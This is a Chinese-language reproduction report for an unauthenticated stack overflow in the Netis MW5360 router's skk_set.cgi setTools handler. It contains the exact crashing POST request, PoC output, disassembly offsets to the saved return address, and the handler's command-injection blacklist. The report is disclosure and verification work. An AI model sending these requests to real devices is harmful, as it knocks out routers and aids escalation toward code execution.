# VULN-mw5360-30-stkof-settools-ipaddr —— Netis MW5360 V1.0.1.7563 skk_set.cgi setTools/IpAddr sprintf 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `setTools`（0x41458c）
- 类型：CWE-121 栈缓冲区溢出 —— `sprintf` 把表单值 `IpAddr` 无长度限制地写进 0x80 字节栈缓冲区
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `tools_set=1`、`type=1`、`IpAddr` 为 300 个 `'a'`
- 可观察现象（对照 → 触发）：
  - 对照：`tools_set=1&type=1&IpAddr=127.0.0.1` → HTTP 200 `["SUCCESS"]`，`/var/log/boa.log` 无崩溃记录
  - 触发：`IpAddr` = 300 个 `'a'` → HTTP 200 且 **body 为空**（CGI 中途死掉），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带的 segv_handler 捕获到 SIGSEGV）；
    随后的 `skk_set.cgi` 请求返回 `["LOCK"]`（崩溃的 CGI 留下了 `/tmp/lock_all.lock`）
  - `boa` 进程本身仍存活（`GET /login.html` → 200），死掉的只是该次 CGI 子进程
- 证据（本目录）：
  - `evidence/VULN-mw5360-30-stkof-settools-ipaddr.pcap` —— 82 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-30-stkof-settools-ipaddr.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出可控到保存的 `$ra`（被 0x61616161 覆盖），
未进一步验证代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可（`skk_set.cgi` 的 `flags=1` 表项在默认 MIB 下会被
  `IGD_GetCgiHandler` 放行，容器实测无 Cookie 进去 handler）。
- 触发只需三个表单字段：`tools_set=1`（`atoi` 非 0 才继续）、`type=1`（选 ping 模板）、
  超长 `IpAddr`。`IpAddr` 是**纯字母数字**，不含任何被 4 字节黑名单拦下的字节
  （空格 0x20 / `|` 0x7c / `;` 0x3b / `&` 0x26），因此黑名单检查必须放行。
- 与已交付 `VULN-mw5360-01-cmdinj-settools` 的关系：同一个函数、同一个表单字段，但漏洞类别不同 ——
  VULN-01 是 shell 命令注入（靠反引号 / `$()` / `${IFS}` 越过四字节黑名单），本条是
  `sprintf` 到 0x80 栈缓冲区的内存越界写（纯字母数字也触发），根因与修复点都不同
  （前者要修命令拼接/转义，后者要把 `sprintf` 换成带长度上限的写法）。
- 只影响该次请求的 CGI 子进程：`boa` 仍服务（`/login.html` 200），但 `/tmp/lock_all.lock`
  残留会让后续 skk_set 请求返回 `["LOCK"]`。
- 未验证：真实设备上是否同样，以及该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_get2_5 netis-mw5360:1.0.1.7563`（镜像名按 `docker images` 自发现），
  `docker port mw5360_get2_5 80/tcp` 得宿主端口 56420
- 容器内观测（lab 特有）：需要 `docker exec mw5360_get2_5 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_get2_5 "$IMG"
PORT=$(docker port mw5360_get2_5 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC（可选先验证；跑完容器就处于崩溃后的 LOCK 态，需换新容器再跑）
python3 poc/vuln-mw5360-30-stkof-settools-ipaddr.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-30-stkof-settools-ipaddr.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-30-stkof-settools-ipaddr \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 4) 写报告后，用同一 nonce 复跑（新容器）并回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-30-stkof-settools-ipaddr.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-30-stkof-settools-ipaddr \
    --nonce RV-4956bb71c93c883c9959c1fd --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-30-stkof-settools-ipaddr.pcap`，82 帧，33.1 KB
- sha256：`2268e23cd7970d797a565f31e0747a2b56ca0d458deb0b7ff3c8a43bf5f3435b`
- 本次运行 nonce：`RV-4956bb71c93c883c9959c1fd`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，出现 5 次，
  repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56420,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 25: 200（未登录 `login_flag=0`）
  - frame 34: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 35：
    `tools_set=1&type=1&IpAddr=127.0.0.1`）→ frame 39: 200，body `["SUCCESS"]`
  - frame 48: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 326：
    `tools_set=1&type=1&IpAddr=` + 300 个 `a`，见 hex 746f6f6c735f7365743d…616161）→ frame 52: 200，body **为空**
  - frame 62: `POST /cgi-bin/skk_set.cgi`（崩溃后，Content-Length 35：`tools_set=1&type=1&IpAddr=127.0.0.1`）
    → frame 67: 200，body `["LOCK"]`
  - frame 75: `GET /login.html` → frame 77: 200（5107 字节）
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56420

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: tools_set=1 & type=1 & IpAddr=127.0.0.1 -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short IpAddr adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: IpAddr=300 x 'a' does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail=./skk_set.cgi(segv_handler+0x40)[0x4071d0] | ping: bad address 'aaaa…'
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS …
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
`/tmp/lock_all.lock` 存在；`netis.cgi` 子进程已消失、`boa` 仍在。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- `skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）。
  第 57 项：`name="tools_set"`，`w1=0x41458c (setTools)`，w2..w4=0。
- `setTools`（0x41458c）栈帧 0xc8：`sw $ra, 0xc4($sp)`、`sw $fp, 0xc0($sp)`、`sw $s0, 0xbc($sp)`：
  - 0x4145bc：`memset($fp+0x34, 0, 0x80)` —— **0x80 字节**栈缓冲区
  - 0x4145fc：`get_form_value(params, "tools_set")` → `atoi()` 必须非 0（0x414604..0x41461c）
  - 0x41463c：`get_form_value(params, "IpAddr")`（字符串 0x427884）
  - 0x414654：`get_form_value(params, "type")`（字符串 0x42788c）→ `atoi()`
  - 0x41467c..0x414750：逐字节黑名单，仅 `0x20`(空格) / `0x7c`(`|`) / `0x3b`(`;`) / `0x26`(`&`)；
    命中即 `RunSystemCmd("echo '' > %s &", "/tmp/result")`（0x414694..0x414714）并返回 126
  - type==1（0x414764..0x414784）：`sprintf($fp+0x34, "ping -c 4 -s 56 %s -W 1000 > %s &",
    IpAddr, "/tmp/result")`（模板 0x4278a4）——**无长度检查**
  - 0x414818：`system($fp+0x34)`
  - 0x414834：`lw $ra, 0xc4($sp)` / 0x414844：`jr $ra`
- 距离：`0xc4 - 0x34 = 0x90 = 144` 字节。格式串固定部分约 40 字节，故 `IpAddr` 长度 > 88 即越界，
  104 字节左右覆盖保存的 `$ra`。300 个 `'a'` 使格式化结果约 340 字节 → 保存的 `$s0`/`$fp`/`$ra`
  被 `0x61616161` 覆盖 → 返回时 SIGSEGV。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。
- 触发前 boa.log 还留下 `----------[tools_set=1]----------` 与 `[loop_set,3359] ret=126`
  （loop_set 处理该表项的日志标记，返回值为 setTools 的 0x7e=126），说明分派确实落在 tools_set 表项上。
- 触发时 `system()` 仍执行了 ping（容器日志里 `ping: bad address 'aaaa…'`），随后才崩在返回。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `tools_set=1&type=1&IpAddr=127.0.0.1` | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `tools_set=1&type=1&IpAddr=` 300 个 `a` | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」→ PASS
（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 `0x61616161`（`'a'*4`），足以稳定崩溃；但未构造
  可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只
  到“可覆盖 `$ra` 的四字节”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **阈值未精确量化**：已测 9 字节的 `127.0.0.1` 不崩、300 字节崩；精确临界值未逐字节标定
  （静态距离 `0x90 = 144`，格式串固定部分约 40 字节，故约 105 字节起覆盖 `$ra`）。
- **未测 type=2（traceroute）与 IPv6 分支**：0x4147a0 分支同样把 `IpAddr` 拼进 0x80 缓冲区的
  `sprintf`，静态看也可溢出，但本 PoC 只验证 type=1。
- **未测其它字段**：本轮未逐字段重测 `tools_set` 的其它取值分支。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-01-cmdinj-settools.md`（同一函数的命令注入）、
  `REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（skk_set.cgi 另一处栈溢出）、
  `REPORT-VULN-mw5360-09-stkof-wlbase-ssid.md`（Base64decode 栈溢出）
